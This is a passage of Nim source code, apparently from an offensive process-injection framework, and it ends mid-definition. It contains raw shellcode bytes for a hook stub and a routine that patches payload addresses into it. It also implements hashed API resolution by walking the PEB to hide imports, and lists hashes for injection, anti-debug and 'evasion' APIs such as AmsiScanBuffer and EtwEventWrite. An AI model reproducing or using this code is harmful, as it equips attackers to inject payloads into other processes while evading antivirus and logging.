      0xF9, 0x48, 0x8D, 0x9C, 0x24, 0x80, 0x00, 0x00, 0x00, 0xBA, 0xFF, 0x01, 0x1F, 0x00, 0xC7, 0x84,
      0x24, 0xA0, 0x00, 0x00, 0x00, 0x30, 0x00, 0x00, 0x00, 0x48, 0xC7, 0x84, 0x24, 0xA8, 0x00, 0x00,
      0x00, 0x00, 0x00, 0x00, 0x00, 0x49, 0x89, 0xD9, 0xC7, 0x84, 0x24, 0xB8, 0x00, 0x00, 0x00, 0x40,
      0x00, 0x00, 0x00, 0x48, 0xC7, 0x84, 0x24, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x48,
      0xC7, 0x84, 0x24, 0xC8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x50, 0x00,
      0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24, 0x48, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x40,
      0x20, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x38, 0x02, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x30,
      0x03, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24,
      0x20, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xD7, 0x85, 0xC0, 0x74, 0x4A, 0xC7, 0x44, 0x24, 0x50, 0x00,
      0x00, 0x00, 0x00, 0x49, 0x89, 0xD9, 0x4D, 0x89, 0xF0, 0xBA, 0x04, 0x00, 0x10, 0x00, 0x48, 0xC7,
      0x44, 0x24, 0x48, 0x00, 0x00, 0x00, 0x00, 0x4C, 0x89, 0xF9, 0xC7, 0x44, 0x24, 0x40, 0x20, 0x00,
      0x00, 0x00, 0xC7, 0x44, 0x24, 0x38, 0x03, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x30, 0x02, 0x00,
      0x00, 0x00, 0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24, 0x20, 0x00,
      0x00, 0x00, 0x00, 0xFF, 0xD7, 0x48, 0x8D, 0x8C, 0x24, 0x90, 0x00, 0x00, 0x00, 0x48, 0x8B, 0x55,
      0x10, 0xFF, 0xD6, 0x0F, 0xB7, 0x84, 0x24, 0x90, 0x00, 0x00, 0x00, 0x45, 0x31, 0xC9, 0x45, 0x31,
      0xC0, 0x48, 0x89, 0x5C, 0x24, 0x20, 0x48, 0x8B, 0x4C, 0x24, 0x68, 0x31, 0xD2, 0x48, 0xC7, 0x44,
      0x24, 0x40, 0x00, 0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24, 0x38, 0x00, 0x00, 0x00, 0x00, 0x89,
      0x44, 0x24, 0x30, 0x48, 0x8B, 0x84, 0x24, 0x98, 0x00, 0x00, 0x00, 0x48, 0x89, 0x44, 0x24, 0x28,
      0x41, 0xFF, 0xD5, 0x48, 0x8B, 0x4C, 0x24, 0x68, 0x41, 0xFF, 0xD4, 0x48, 0x8D, 0x65, 0xC8, 0x5B,
      0x5E, 0x5F, 0x41, 0x5C, 0x41, 0x5D, 0x41, 0x5E, 0x41, 0x5F, 0x5D, 0xC3, 0x90, 0x90, 0x90, 0x90,
      0x01, 0x02, 0x03, 0x04, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x4D, 0x85, 0xC0, 0x74, 0x1D, 0x31, 0xC0, 0x66, 0x0F, 0x1F, 0x84, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x44, 0x0F, 0xB6, 0x0C, 0x02, 0x44, 0x88, 0x0C, 0x01, 0x48, 0x83, 0xC0, 0x01, 0x49, 0x39, 0xC0,
      0x75, 0xEE, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x80, 0x39, 0x00, 0x74, 0x1B, 0xBA, 0x01, 0x00, 0x00, 0x00, 0x66, 0x0F, 0x1F, 0x44, 0x00, 0x00,
      0x89, 0xD0, 0x48, 0x83, 0xC2, 0x01, 0x80, 0x7C, 0x11, 0xFF, 0x00, 0x75, 0xF3, 0xC3, 0x66, 0x90,
      0x31, 0xC0, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0x88, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0xDE, 0xAD, 0x10, 0xAF, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x31, 0xC0, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0x49, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x41, 0xFF, 0xE2, 0xC3, 0x90, 0x90,
      0x89, 0xD2, 0x44, 0x8B, 0x05, 0x47, 0xFF, 0xFF, 0xFF, 0x48, 0x89, 0xC8, 0x49, 0x89, 0xD2, 0x49,
      0xC1, 0xEA, 0x02, 0x4E, 0x8D, 0x0C, 0x91, 0x4D, 0x85, 0xD2, 0x74, 0x10, 0x0F, 0x1F, 0x40, 0x00,
      0x44, 0x31, 0x00, 0x48, 0x83, 0xC0, 0x04, 0x4C, 0x39, 0xC8, 0x75, 0xF4, 0x49, 0xC1, 0xE2, 0x02,
      0x4A, 0x8D, 0x04, 0x11, 0x48, 0x01, 0xD1, 0x4C, 0x39, 0xD2, 0x76, 0x14, 0x0F, 0x1F, 0x40, 0x00,
      0x44, 0x30, 0x00, 0x48, 0x83, 0xC0, 0x01, 0x48, 0x39, 0xC1, 0x75, 0xF4, 0xC3, 0x0F, 0x1F, 0x00,
      0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
    ]

    # Patch Caro-Kann stub with three eggs
    proc patchCaroKannStub(payloadAddr: uint64, jumpAddr: uint64, payloadSize: uint32): seq[byte] =
      result = newSeq[byte](2048)
      # Copy full hookShellcode from ThreadlessStompingKann (Common.h)
      copyMem(addr result[0], unsafeAddr CARO_KANN_HOOK_SHELLCODE[0], 2048)

      # Find and patch Egg 1 (0x88888888... - payload address)
      for i in 0..<(result.len - 8):
        if result[i] == 0x88 and result[i+1] == 0x88 and result[i+2] == 0x88 and
           result[i+3] == 0x88 and result[i+4] == 0x88 and result[i+5] == 0x88:
          copyMem(addr result[i], unsafeAddr payloadAddr, 8)
          when defined(VERBOSE):
            echo &"[*] Patched Egg 1 (payload address) at offset {i}"
          break

      # Find and patch Egg 3 (0xDEAD10AF - payload size)
      for i in 0..<(result.len - 4):
        if result[i] == 0xDE and result[i+1] == 0xAD and
           result[i+2] == 0x10 and result[i+3] == 0xAF:
          copyMem(addr result[i], unsafeAddr payloadSize, 4)
          when defined(VERBOSE):
            echo &"[*] Patched Egg 3 (payload size) at offset {i}"
          break

      # Find and patch Egg 2 (49 BA 00 00... - jump address after decryption)
      for i in 0..<(result.len - 13):
        if result[i] == 0x49 and result[i+1] == 0xBA and
           result[i+2] == 0x00 and result[i+3] == 0x00 and
           result[i+10] == 0x41 and result[i+11] == 0xFF and result[i+12] == 0xE2:
          copyMem(addr result[i+2], unsafeAddr jumpAddr, 8)
          when defined(VERBOSE):
            echo &"[*] Patched Egg 2 (jump address) at offset {i+2}"
          break



#═══════════════════════════════════════════════════════════════
# API HASH RESOLVER - Core Runtime Resolution Engine
# DJB2 hashing + PEB walking + Export table parsing
#
# Based on:
# - resources/Caro-Kann/ApiResolve.c (DJB2 implementation)
# - resources/nimvoke/src/nimvoke/dinvoke.nim (PEB walking, export parsing)
#═══════════════════════════════════════════════════════════════

when USE_IAT_HASHING:
  import winim/lean
  import std/strutils

  # PEB and LDR structures for manual DLL enumeration
  # Use the same structures as in nimvoke for compatibility
  type
    LDR_DATA_TABLE_ENTRY* {.pure.} = object
      InLoadOrderLinks*: LIST_ENTRY
      InMemoryOrderLinks*: LIST_ENTRY
      InInitializationOrderLinks*: LIST_ENTRY
      DllBase*: PVOID
      EntryPoint*: PVOID
      SizeOfImage*: DWORD
      Pad1*: DWORD
      FullDllName*: UNICODE_STRING
      BaseDllName*: UNICODE_STRING

  #═══════════════════════════════════════════════════════════════
  # DJB2 Hash Functions
  #═══════════════════════════════════════════════════════════════

  proc djb2Hash*(str: string): uint32 =
    ## DJB2 hash algorithm for ASCII strings
    ## Port from Caro-Kann ApiResolve.c (lines 137-146)
    var hash: uint32 = 5381
    for c in str:
      hash = ((hash shl 5) + hash) + uint32(c)  # hash * 33 + c
    return hash

  proc djb2HashUnicode*(wstr: ptr UncheckedArray[uint16], length: int): uint32 =
    ## DJB2 hash for Unicode strings (WCHAR* from PEB)
    ## Converts to lowercase and hashes (matches Caro-Kann unicode_djb2)
    var hash: uint32 = 5381
    for i in 0..<length:
      let c = wstr[i]
      if c == 0:
        break
      # Convert to lowercase (A-Z -> a-z)
      var lowerChar = c
      if c >= 0x41 and c <= 0x5A:  # 'A'..'Z' (0x41-0x5A)
        lowerChar = c + 0x20  # to lowercase
      # Only hash ASCII characters (ignore high bytes)
      hash = ((hash shl 5) + hash) + uint32(lowerChar)
    return hash

  #═══════════════════════════════════════════════════════════════
  # PEB Access
  #═══════════════════════════════════════════════════════════════

  proc getPEB(): pointer {.asmNoStackFrame.} =
    ## Get PEB pointer via GS register using inline assembly
    ## x64: gs:[0x60] contains PEB pointer
    ## Uses AT&T syntax for compatibility with other modules
    when defined(amd64) or defined(x86_64):
      asm """
        pushq %rbx
        xorq %rdi, %rdi
        mulq %rdi
        addq $0x30, %rdi
        addq $0x30, %rdi
        movq %gs:(%rdi), %rax
        popq %rbx
        ret
      """
    else:
      {.error: "IAT hashing only supports x64".}

  #═══════════════════════════════════════════════════════════════
  # PEB Walking - Find DLL Base Address by Hash
  #═══════════════════════════════════════════════════════════════

  proc getDllBase*(dllHash: uint32): pointer =
    ## Walk PEB to find DLL base address by hash
    ## Based on nimvoke dinvoke.nim getModuleHandleByHash() (lines 23-38)

    when defined(VERBOSE):
      echo &"[*] Searching for DLL with hash: 0x{dllHash:08X}"

    let peb = cast[PPEB](getPEB())
    if peb.isNil or peb.Ldr.isNil:
      when defined(VERBOSE):
        echo "[!] Failed to access PEB"
      return nil

    # Get head of InLoadOrderModuleList (similar to nimvoke approach)
    # Reserved2[1] points to InMemoryOrderModuleList head
    let head = cast[ptr LDR_DATA_TABLE_ENTRY](
      cast[LIST_ENTRY](cast[ptr PEB_LDR_DATA](peb.Ldr)[].Reserved2[1]).Flink
    )[]
    let tail = head.InLoadOrderLinks.Blink
    var cursor = head
    var iterations = 0
    const MAX_ITERATIONS = 100  # Safety limit

    # Walk the linked list
    while iterations < MAX_ITERATIONS:
      inc iterations

      # Hash the BaseDllName
      if cursor.BaseDllName.Buffer != nil and cursor.BaseDllName.Length > 0:
        # Convert Unicode string to ASCII and hash
        var dllName = ""
        let numChars = (cursor.BaseDllName.Length div 2).int

        # Extract DLL name for hashing and debugging
        for i in 0..<numChars:
          let wchar = cast[ptr UncheckedArray[WCHAR]](cursor.BaseDllName.Buffer)[i]
          if wchar == 0:
            break
          if wchar > 0 and wchar < 128:
            dllName.add(chr(wchar.uint8))

        when defined(VERBOSE):
          echo &"  [*] Checking: {dllName}"

        # Compute hash (constants are for uppercase names from PEB)
        let moduleHash = djb2Hash(dllName)

        when defined(VERBOSE):
          echo &"      Hash: 0x{moduleHash:08X}, Target: 0x{dllHash:08X}"

        if moduleHash == dllHash:
          when defined(VERBOSE):
            echo &"  [+] Found DLL at: 0x{cast[uint](cursor.DllBase):X}"
          return cursor.DllBase

      # Check if we've reached the end
      if cast[uint](cursor.InLoadOrderLinks.Flink) == cast[uint](addr head):
        break

      # Move to next entry
      cursor = cast[ptr LDR_DATA_TABLE_ENTRY](cursor.InLoadOrderLinks.Flink)[]

    when defined(VERBOSE):
      echo &"[!] DLL not found (hash: 0x{dllHash:08X})"
    return nil

  #═══════════════════════════════════════════════════════════════
  # Export Table Parsing - Find Function Address by Hash
  #═══════════════════════════════════════════════════════════════

  proc getExportByHash*(dllBase: pointer, funcHash: uint32): pointer =
    ## Parse DLL export table to find function address by hash
    ## Port from Caro-Kann ApiResolve.c parseHdrForPtr() (lines 67-102)
    ## and nimvoke dinvoke.nim getProcAddressByHash() (lines 40-86)

    when defined(VERBOSE):
      echo &"[*] Searching for function with hash: 0x{funcHash:08X} in DLL at 0x{cast[uint](dllBase):X}"

    if dllBase.isNil:
      return nil

    # Parse PE headers
    let dosHeader = cast[ptr IMAGE_DOS_HEADER](dllBase)
    if dosHeader.e_magic != 0x5A4D:  # "MZ"
      when defined(VERBOSE):
        echo "[!] Invalid DOS header"
      return nil

    let ntHeaders = cast[ptr IMAGE_NT_HEADERS](cast[ByteAddress](dllBase) + dosHeader.e_lfanew)
    if ntHeaders.Signature != 0x00004550:  # "PE\0\0"
      when defined(VERBOSE):
        echo "[!] Invalid NT headers"
      return nil

    # Get export directory
    let exportDirRva = ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress
    if exportDirRva == 0:
      when defined(VERBOSE):
        echo "[!] No export directory"
      return nil

    let exportDir = cast[ptr IMAGE_EXPORT_DIRECTORY](cast[ByteAddress](dllBase) + exportDirRva)
    let exportDirSize = ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size

    # Get export tables
    let addressOfFunctions = cast[ptr UncheckedArray[DWORD]](cast[ByteAddress](dllBase) + exportDir.AddressOfFunctions)
    let addressOfNames = cast[ptr UncheckedArray[DWORD]](cast[ByteAddress](dllBase) + exportDir.AddressOfNames)
    let addressOfNameOrdinals = cast[ptr UncheckedArray[WORD]](cast[ByteAddress](dllBase) + exportDir.AddressOfNameOrdinals)

    when defined(VERBOSE):
      echo &"  [*] Export directory has {exportDir.NumberOfNames} named exports"

    # Iterate through exported functions
    for i in 0..<exportDir.NumberOfNames.int:
      # Get function name
      let nameRva = addressOfNames[i]
      let funcNamePtr = cast[cstring](cast[ByteAddress](dllBase) + nameRva)
      let funcName = $funcNamePtr

      # Hash and compare
      let nameHash = djb2Hash(funcName)

      when defined(VERBOSE):
        if i < 5:  # Only print first few for debugging
          echo &"  [*] Export[{i}]: {funcName} (hash: 0x{nameHash:08X})"

      if nameHash == funcHash:
        # Found matching function
        let ordinal = addressOfNameOrdinals[i]
        let funcRva = addressOfFunctions[ordinal]
        let funcPtr = cast[pointer](cast[ByteAddress](dllBase) + funcRva)

        # Check for forwarded export
        # Forwarded exports have RVA pointing inside the export directory
        let exportDirStart = cast[ByteAddress](dllBase) + exportDirRva
        let exportDirEnd = exportDirStart + exportDirSize
        if cast[ByteAddress](funcPtr) >= exportDirStart and cast[ByteAddress](funcPtr) < exportDirEnd:
          # This is a forwarded export (e.g., "KERNELBASE.GetProcAddress")
          let forwardStr = $cast[cstring](funcPtr)

          when defined(VERBOSE):
            echo &"  [*] Found forwarded export: {forwardStr}"

          # Parse forward string: "DLL.Function"
          let parts = forwardStr.rsplit(".", maxsplit=1)
          if parts.len == 2:
            let fwdDllName = parts[0] & ".dll"
            let fwdFuncName = parts[1]
            let fwdDllHash = djb2Hash(fwdDllName.toLowerAscii())
            let fwdFuncHash = djb2Hash(fwdFuncName)

            when defined(VERBOSE):
              echo &"  [*] Resolving forward: {fwdDllName}!{fwdFuncName}"

            # Recursively resolve forwarded function
            let fwdDllBase = getDllBase(fwdDllHash)
            if not fwdDllBase.isNil:
              return getExportByHash(fwdDllBase, fwdFuncHash)

          when defined(VERBOSE):
            echo "[!] Failed to parse forwarded export"
          return nil

        # Not forwarded - return function address
        when defined(VERBOSE):
          echo &"  [+] Found function at: 0x{cast[uint](funcPtr):X}"
        return funcPtr

    when defined(VERBOSE):
      echo &"[!] Function not found (hash: 0x{funcHash:08X})"
    return nil

  #═══════════════════════════════════════════════════════════════
  # Master Resolver
  #═══════════════════════════════════════════════════════════════

  proc resolveApiByHash*(dllHash: uint32, funcHash: uint32): pointer =
    ## Master API resolution function
    ## Combines PEB walking and export table parsing

    when defined(VERBOSE):
      echo &"[*] Resolving API: DLL hash=0x{dllHash:08X}, Func hash=0x{funcHash:08X}"

    # Find DLL base address
    let dllBase = getDllBase(dllHash)
    if dllBase.isNil:
      when defined(VERBOSE):
        echo "[!] Failed to find DLL"
      return nil

    # Find function in DLL exports
    let funcPtr = getExportByHash(dllBase, funcHash)
    if funcPtr.isNil:
      when defined(VERBOSE):
        echo "[!] Failed to find function in DLL"
      return nil

    when defined(VERBOSE):
      echo &"[+] Successfully resolved API at: 0x{cast[uint](funcPtr):X}"
    return funcPtr

  #═══════════════════════════════════════════════════════════════
  # Exports (when module is disabled, provide empty stubs)
  #═══════════════════════════════════════════════════════════════

else:
  # When IAT hashing is disabled, provide stub implementations
  proc djb2Hash*(str: string): uint32 = 0
  proc getDllBase*(dllHash: uint32): pointer = nil
  proc getExportByHash*(dllBase: pointer, funcHash: uint32): pointer = nil
  proc resolveApiByHash*(dllHash: uint32, funcHash: uint32): pointer = nil


#═══════════════════════════════════════════════════════════════
# API HASH CONSTANTS
# Pre-computed DJB2 hashes for Windows APIs and DLLs
#═══════════════════════════════════════════════════════════════

# DLL Name Hashes (case-sensitive, match PEB names)
const
  HASH_KERNEL32*    = 0x6DDB9555'u32  # KERNEL32.DLL
  HASH_KERNELBASE*  = 0x03EC3FEB'u32  # KERNELBASE.dll
  HASH_NTDLL*       = 0x22D3B5ED'u32  # ntdll.dll
  HASH_ADVAPI32*    = 0x64BBBD89'u32  # ADVAPI32.dll
  HASH_USER32*      = 0x22095B73'u32  # USER32.dll
  HASH_GDI32*       = 0x70129328'u32  # GDI32.dll
  HASH_MSVCRT*      = 0xFF6C2F6E'u32  # msvcrt.dll
  HASH_AMSI*        = 0xDAF90FD9'u32  # amsi.dll

# Memory Management APIs
const
  HASH_VirtualAlloc*        = 0x382C0F97'u32  # VirtualAlloc
  HASH_VirtualAllocEx*      = 0xF36E5AB4'u32  # VirtualAllocEx
  HASH_VirtualFree*         = 0x668FCF2E'u32  # VirtualFree
  HASH_VirtualProtect*      = 0x844FF18D'u32  # VirtualProtect
  HASH_VirtualProtectEx*    = 0xD812922A'u32  # VirtualProtectEx
  HASH_VirtualQuery*        = 0xCC18C4BA'u32  # VirtualQuery
  HASH_VirtualQueryEx*      = 0x84AD58FE'u32  # VirtualQueryEx

# Process/Thread APIs
const
  HASH_CreateThread*        = 0x7F08F451'u32  # CreateThread
  HASH_CreateRemoteThread*  = 0xAA30775D'u32  # CreateRemoteThread
  HASH_OpenProcess*         = 0x7136FDD6'u32  # OpenProcess
  HASH_OpenThread*          = 0x806CB78F'u32  # OpenThread
  HASH_TerminateProcess*    = 0x9FCFEA41'u32  # TerminateProcess
  HASH_TerminateThread*     = 0xCFE2EF1A'u32  # TerminateThread
  HASH_SuspendThread*       = 0x8BF7525F'u32  # SuspendThread
  HASH_ResumeThread*        = 0x74162A6E'u32  # ResumeThread
  HASH_GetThreadContext*    = 0xEBA2CFC2'u32  # GetThreadContext
  HASH_SetThreadContext*    = 0x7E20964E'u32  # SetThreadContext
  HASH_QueueUserAPC*        = 0x76C0C4BD'u32  # QueueUserAPC
  HASH_WaitForSingleObject* = 0xECCDA1BA'u32  # WaitForSingleObject
  HASH_CreateProcessA*      = 0x8F69A6A3'u32  # CreateProcessA

# Dynamic Loading APIs
const
  HASH_LoadLibraryA*        = 0x5FBFF0FB'u32  # LoadLibraryA
  HASH_LoadLibraryW*        = 0x5FBFF0E3'u32  # LoadLibraryW
  HASH_GetProcAddress*      = 0xCF31BB1F'u32  # GetProcAddress
  HASH_GetModuleHandleA*    = 0x5A153F58'u32  # GetModuleHandleA
  HASH_GetModuleHandleW*    = 0x5A153F40'u32  # GetModuleHandleW
  HASH_FreeLibrary*         = 0x05A021E3'u32  # FreeLibrary

# Memory Operations
const
  HASH_WriteProcessMemory*  = 0x6F22E8C8'u32  # WriteProcessMemory
  HASH_ReadProcessMemory*   = 0xB8932459'u32  # ReadProcessMemory
  HASH_RtlMoveMemory*       = 0x65365B36'u32  # RtlMoveMemory
  HASH_RtlCopyMemory*       = 0x21F8BC23'u32  # RtlCopyMemory
  HASH_RtlZeroMemory*       = 0x4066E915'u32  # RtlZeroMemory

# Fiber APIs
const
  HASH_CreateFiber*         = 0x2A71ED7E'u32  # CreateFiber
  HASH_ConvertThreadToFiber* = 0xF4F2DB80'u32  # ConvertThreadToFiber
  HASH_SwitchToFiber*       = 0x79A1BB38'u32  # SwitchToFiber
  HASH_DeleteFiber*         = 0x8F0BCAD5'u32  # DeleteFiber

# Debugging/Anti-Debug APIs
const
  HASH_IsDebuggerPresent*   = 0x5D7BE0D8'u32  # IsDebuggerPresent
  HASH_CheckRemoteDebuggerPresent* = 0x9208F5FD'u32  # CheckRemoteDebuggerPresent
  HASH_NtQueryInformationProcess* = 0xD034FC62'u32  # NtQueryInformationProcess

# Handle/Object APIs
const
  HASH_CloseHandle*         = 0x3870CA07'u32  # CloseHandle
  HASH_DuplicateHandle*     = 0x2E3AA7C4'u32  # DuplicateHandle

# Evasion APIs (AMSI, ETW)
const
  HASH_AmsiScanBuffer*      = 0x29FCD18E'u32  # AmsiScanBuffer
  HASH_EtwEventWrite*       = 0x24A8D022'u32  # EtwEventWrite

# Other Utility APIs
const
  HASH_GetLastError*        = 0xE65F9F7D'u32  # GetLastError
  HASH_Sleep*               = 0x0E19E5FE'u32  # Sleep
  HASH_FlushInstructionCache* = 0x72FFC0C8'u32  # FlushInstructionCache

# Thread Pool APIs (for Pool Party techniques) - PLACEHOLDER
# These need to be generated, using placeholder values for now
const
  HASH_CreateThreadpool*           = 0x00000001'u32  # CreateThreadpool (TODO)
  HASH_CreateThreadpoolWait*       = 0x00000002'u32  # CreateThreadpoolWait (TODO)
  HASH_SetThreadpoolWait*          = 0x00000003'u32  # SetThreadpoolWait (TODO)
  HASH_CreateThreadpoolTimer*      = 0x00000004'u32  # CreateThreadpoolTimer (TODO)
  HASH_SetThreadpoolTimer*         = 0x00000005'u32  # SetThreadpoolTimer (TODO)
  HASH_TpAllocWork*                = 0x00000006'u32  # TpAllocWork (TODO)
  HASH_TpPostWork*                 = 0x00000007'u32  # TpPostWork (TODO)
  HASH_TpReleaseWork*              = 0x00000008'u32  # TpReleaseWork (TODO)
  HASH_NtCreateWorkerFactory*      = 0x00000009'u32  # NtCreateWorkerFactory (TODO)


#═══════════════════════════════════════════════════════════════
# API FUNCTION POINTER TYPES
# Type-safe function pointer definitions for runtime-resolved APIs
#═══════════════════════════════════════════════════════════════

import winim/lean

# Memory Management Function Types
type
  VirtualAllocFunc* = proc(
    lpAddress: LPVOID,
    dwSize: SIZE_T,
    flAllocationType: DWORD,
    flProtect: DWORD
  ): LPVOID {.stdcall.}

  VirtualAllocExFunc* = proc(
    hProcess: HANDLE,
    lpAddress: LPVOID,
    dwSize: SIZE_T,
    flAllocationType: DWORD,
    flProtect: DWORD
  ): LPVOID {.stdcall.}

  VirtualFreeFunc* = proc(
    lpAddress: LPVOID,
    dwSize: SIZE_T,
    dwFreeType: DWORD
  ): WINBOOL {.stdcall.}

  VirtualProtectFunc* = proc(
    lpAddress: LPVOID,
    dwSize: SIZE_T,
    flNewProtect: DWORD,
    lpflOldProtect: PDWORD
  ): WINBOOL {.stdcall.}

  VirtualProtectExFunc* = proc(
    hProcess: HANDLE,
    lpAddress: LPVOID,
    dwSize: SIZE_T,
    flNewProtect: DWORD,
    lpflOldProtect: PDWORD
  ): WINBOOL {.stdcall.}

  VirtualQueryFunc* = proc(
    lpAddress: LPCVOID,
    lpBuffer: PMEMORY_BASIC_INFORMATION,
    dwLength: SIZE_T
  ): SIZE_T {.stdcall.}

  VirtualQueryExFunc* = proc(
    hProcess: HANDLE,
    lpAddress: LPCVOID,
    lpBuffer: PMEMORY_BASIC_INFORMATION,
    dwLength: SIZE_T
  ): SIZE_T {.stdcall.}

# Process/Thread Function Types
type
  CreateThreadFunc* = proc(
    lpThreadAttributes: LPSECURITY_ATTRIBUTES,
    dwStackSize: SIZE_T,
    lpStartAddress: LPTHREAD_START_ROUTINE,
    lpParameter: LPVOID,
    dwCreationFlags: DWORD,
    lpThreadId: LPDWORD
  ): HANDLE {.stdcall.}

  CreateRemoteThreadFunc* = proc(
    hProcess: HANDLE,
    lpThreadAttributes: LPSECURITY_ATTRIBUTES,
    dwStackSize: SIZE_T,
    lpStartAddress: LPTHREAD_START_ROUTINE,
    lpParameter: LPVOID,
    dwCreationFlags: DWORD,
    lpThreadId: LPDWORD
  ): HANDLE {.stdcall.}

  OpenProcessFunc* = proc(
    dwDesiredAccess: DWORD,
    bInheritHandle: WINBOOL,
    dwProcessId: DWORD
  ): HANDLE {.stdcall.}

  OpenThreadFunc* = proc(
    dwDesiredAccess: DWORD,
    bInheritHandle: WINBOOL,
    dwThreadId: DWORD
  ): HANDLE {.stdcall.}

  TerminateProcessFunc* = proc(
    hProcess: HANDLE,
    uExitCode: UINT
  ): WINBOOL {.stdcall.}

  TerminateThreadFunc* = proc(
    hThread: HANDLE,
    dwExitCode: DWORD
  ): WINBOOL {.stdcall.}

  SuspendThreadFunc* = proc(
    hThread: HANDLE
  ): DWORD {.stdcall.}

  ResumeThreadFunc* = proc(
    hThread: HANDLE
  ): DWORD {.stdcall.}

  GetThreadContextFunc* = proc(
    hThread: HANDLE,
    lpContext: LPCONTEXT
  ): WINBOOL {.stdcall.}

  SetThreadContextFunc* = proc(
    hThread: HANDLE,
    lpContext: ptr CONTEXT
  ): WINBOOL {.stdcall.}

  QueueUserAPCFunc* = proc(
    pfnAPC: PAPCFUNC,
    hThread: HANDLE,
    dwData: ULONG_PTR
  ): DWORD {.stdcall.}

  WaitForSingleObjectFunc* = proc(
    hHandle: HANDLE,
    dwMilliseconds: DWORD
  ): DWORD {.stdcall.}

  CreateProcessAFunc* = proc(
    lpApplicationName: LPCSTR,
    lpCommandLine: LPSTR,
    lpProcessAttributes: LPSECURITY_ATTRIBUTES,
    lpThreadAttributes: LPSECURITY_ATTRIBUTES,
    bInheritHandles: WINBOOL,
    dwCreationFlags: DWORD,
    lpEnvironment: LPVOID,
    lpCurrentDirectory: LPCSTR,
    lpStartupInfo: LPSTARTUPINFOA,
    lpProcessInformation: LPPROCESS_INFORMATION
  ): WINBOOL {.stdcall.}

# Dynamic Loading Function Types
type
  LoadLibraryAFunc* = proc(
    lpLibFileName: LPCSTR
  ): HMODULE {.stdcall.}

  LoadLibraryWFunc* = proc(
    lpLibFileName: LPCWSTR
  ): HMODULE {.stdcall.}

  GetProcAddressFunc* = proc(
    hModule: HMODULE,
    lpProcName: LPCSTR
  ): pointer {.stdcall.}

  GetModuleHandleAFunc* = proc(
    lpModuleName: LPCSTR
  ): HMODULE {.stdcall.}

  GetModuleHandleWFunc* = proc(
    lpModuleName: LPCWSTR
  ): HMODULE {.stdcall.}

  FreeLibraryFunc* = proc(
    hLibModule: HMODULE
  ): WINBOOL {.stdcall.}

# Memory Operations Function Types
type
  WriteProcessMemoryFunc* = proc(
    hProcess: HANDLE,
    lpBaseAddress: LPVOID,
    lpBuffer: LPCVOID,
    nSize: SIZE_T,
    lpNumberOfBytesWritten: ptr SIZE_T
  ): WINBOOL {.stdcall.}

  ReadProcessMemoryFunc* = proc(
    hProcess: HANDLE,
    lpBaseAddress: LPCVOID,
    lpBuffer: LPVOID,
    nSize: SIZE_T,
    lpNumberOfBytesRead: ptr SIZE_T
  ): WINBOOL {.stdcall.}

  RtlMoveMemoryFunc* = proc(
    Destination: PVOID,
    Source: pointer,
    Length: SIZE_T
  ) {.stdcall.}

  RtlCopyMemoryFunc* = proc(
    Destination: PVOID,
    Source: pointer,
    Length: SIZE_T
  ) {.stdcall.}

  RtlZeroMemoryFunc* = proc(
    Destination: PVOID,
    Length: SIZE_T
  ) {.stdcall.}

# Fiber Function Types
type
  CreateFiberFunc* = proc(
    dwStackSize: SIZE_T,
    lpStartAddress: pointer,
    lpParameter: LPVOID
  ): LPVOID {.stdcall.}

  ConvertThreadToFiberFunc* = proc(
    lpParameter: LPVOID
  ): LPVOID {.stdcall.}

  SwitchToFiberFunc* = proc(
    lpFiber: LPVOID
  ) {.stdcall.}

  DeleteFiberFunc* = proc(
    lpFiber: LPVOID
  ) {.stdcall.}

# Debugging/Anti-Debug Function Types
type
  IsDebuggerPresentFunc* = proc(): WINBOOL {.stdcall.}

  CheckRemoteDebuggerPresentFunc* = proc(
    hProcess: HANDLE,
    pbDebuggerPresent: ptr WINBOOL
  ): WINBOOL {.stdcall.}

# Handle/Object Function Types
type
  CloseHandleFunc* = proc(
    hObject: HANDLE
  ): WINBOOL {.stdcall.}

  DuplicateHandleFunc* = proc(
    hSourceProcessHandle: HANDLE,
